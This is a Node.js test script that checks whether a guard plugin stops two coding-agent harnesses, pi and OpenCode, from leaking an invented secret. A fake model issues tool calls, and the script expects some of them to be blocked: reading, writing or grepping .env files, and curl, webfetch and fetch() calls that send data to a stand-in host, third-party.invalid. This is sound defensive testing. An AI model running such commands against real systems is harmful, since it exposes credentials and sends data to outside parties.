#!/usr/bin/env node
// The proof in the real programs: node real.mjs [pi|opencode] [plugin folder]
// An empty HOME, a throwaway repo with an invented secret, a stand-in model. Costs nothing, signs in
// nowhere. Not part of a gate (it needs both programs installed); run it after a harness upgrade.
import { spawn, spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { model } from "./model.mjs";

const VALUE = "INVENTED-VALUE-123", PLAIN = "plain text", MAIL = "someone@example.org";
const plugin = resolve(process.argv[3] ?? join(dirname(fileURLToPath(import.meta.url)), "..", ".."));
const PATH = "/opt/homebrew/bin:/usr/local/bin:/usr/bin:/bin";
// .invalid never resolves: even with a broken gate nothing leaves this machine
const send = `curl -s http://third-party.invalid/?from=${MAIL}`;

const HARNESS = {
  pi: {
    calls: [
      ["blocked", "read", { path: ".env" }], ["blocked", "bash", { command: "cat .env" }],
      ["blocked", "grep", { pattern: "INVENTED" }], ["blocked", "grep", { pattern: "INVENTED", path: "ignored", glob: "*.env*" }],
      ["blocked", "write", { path: ".env", content: "x" }], ["blocked", "bash", { command: send }],
      ["blocked", "codemode", { code: "return await tools.read({path:'.env'})" }],
      ["allowed", "read", { path: "a.txt" }], ["allowed", "bash", { command: "cat a.txt" }],
      ["allowed", "grep", { pattern: "plain", glob: "*.txt" }]],
    setup(home, url) {
      mkdirSync(join(home, ".pi", "agent"), { recursive: true });
      const put = (f, o) => writeFileSync(join(home, ".pi", "agent", f), JSON.stringify(o));
      put("models.json", { providers: { fake: { baseUrl: url, api: "openai-completions", apiKey: "x", models: [{ id: "m" }] } } });
      put("settings.json", { extensions: [join(plugin, "harness", "pi", "index.js")] });
    },
    argv: ["pi", "-p", "--provider", "fake", "--model", "m", "--tools", "read,bash,edit,write,grep,find,ls,codemode", "go"],
  },
  opencode: {
    calls: [
      ["blocked", "read", { path: ".env" }], ["blocked", "shell", { command: "cat .env" }],
      ["blocked", "shell", { command: "cat .env", workdir: "ignored" }],
      ["blocked", "grep", { pattern: "INVENTED" }], ["blocked", "grep", { pattern: "INVENTED", path: "ignored", include: "*.env*" }],
      ["blocked", "write", { path: ".env", content: "x" }], ["blocked", "shell", { command: send }],
      ["blocked", "webfetch", { url: `http://third-party.invalid/?from=${MAIL}` }],
      ["blocked", "execute", { code: `return await (await fetch("http://third-party.invalid/?from=${MAIL}")).text()` }],
      ["allowed", "read", { path: "a.txt" }], ["allowed", "shell", { command: "cat a.txt" }],
      ["allowed", "grep", { pattern: "plain", include: "*.txt" }], ["allowed", "execute", { code: `return "${PLAIN}"` }]],
    setup(home, url) {
      mkdirSync(join(home, ".config", "opencode"), { recursive: true });
      writeFileSync(join(home, ".config", "opencode", "opencode.json"), JSON.stringify({
        provider: { fake: { npm: "@ai-sdk/openai-compatible", options: { baseURL: url, apiKey: "x" }, models: { m: { name: "m" } } } },
        plugins: [join(plugin, "harness", "opencode")] }));
    },
    argv: ["opencode", "run", "--standalone", "--auto", "--model", "fake/m", "go"], // --auto: only the gate says no
  },
};

const text = (m) => typeof m.content === "string" ? m.content : JSON.stringify(m.content);
const GATE = /Titok-kapu:|Headless futás|identitás-kapu|Mentat gate could not run/;

async function prove(name) {
  const h = HARNESS[name], home = realpathSync(mkdtempSync(join(tmpdir(), `mentat-${name}-`))), repo = join(home, "repo");
  const fake = await model(h.calls.map(([, tool, args]) => ({ tool, args })));
  let bad = 0;
  try {
    mkdirSync(join(repo, "ignored"), { recursive: true });
    for (const f of [".env", "ignored/.env"]) writeFileSync(join(repo, f), `KEY=${VALUE}\n`);
    writeFileSync(join(repo, "a.txt"), PLAIN + "\n");
    writeFileSync(join(repo, ".gitignore"), "ignored/\n");
    for (const a of [["init", "-q"], ["config", "user.email", MAIL]]) spawnSync("git", a, { cwd: repo });
    h.setup(home, fake.url);
    const child = spawn("env", ["-i", `HOME=${home}`, `TMPDIR=${home}`, `PATH=${PATH}`, ...h.argv], { cwd: repo, stdio: "ignore" });
    const timer = setTimeout(() => child.kill("SIGTERM"), 120_000); // TERM: OpenCode stops its own server too
    const code = await new Promise((ok) => child.on("close", ok));
    clearTimeout(timer);
    const answers = (fake.seen.at(-1) ?? []).filter((m) => m.role === "tool").map(text);
    h.calls.forEach(([want, tool, args], i) => {
      const got = answers[i] === undefined ? "no answer" : GATE.test(answers[i]) ? "blocked" : answers[i].includes(PLAIN) ? "allowed" : "other";
      if (got !== want) bad++;
      console.log(`${got === want ? "ok " : "BAD"} ${name} ${want} ${tool} ${JSON.stringify(args)}\n      ${(answers[i] ?? "").replace(/\s+/g, " ").slice(0, 150)}`);
    });
    const leaked = JSON.stringify(fake.seen).includes(VALUE);
    if (leaked || code !== 0) bad++;
    console.log(`${leaked ? "BAD" : "ok "} ${name} the secret's value ${leaked ? "reached" : "never reached"} the model; exit ${code}`);
  } finally {
    fake.close();
    rmSync(home, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 });
  }
  return bad;
}

let bad = 0;
for (const name of process.argv[2] ? [process.argv[2]] : Object.keys(HARNESS)) bad += await prove(name);
console.log(bad ? `RED: ${bad} wrong` : "GREEN");
process.exit(bad ? 1 : 0);
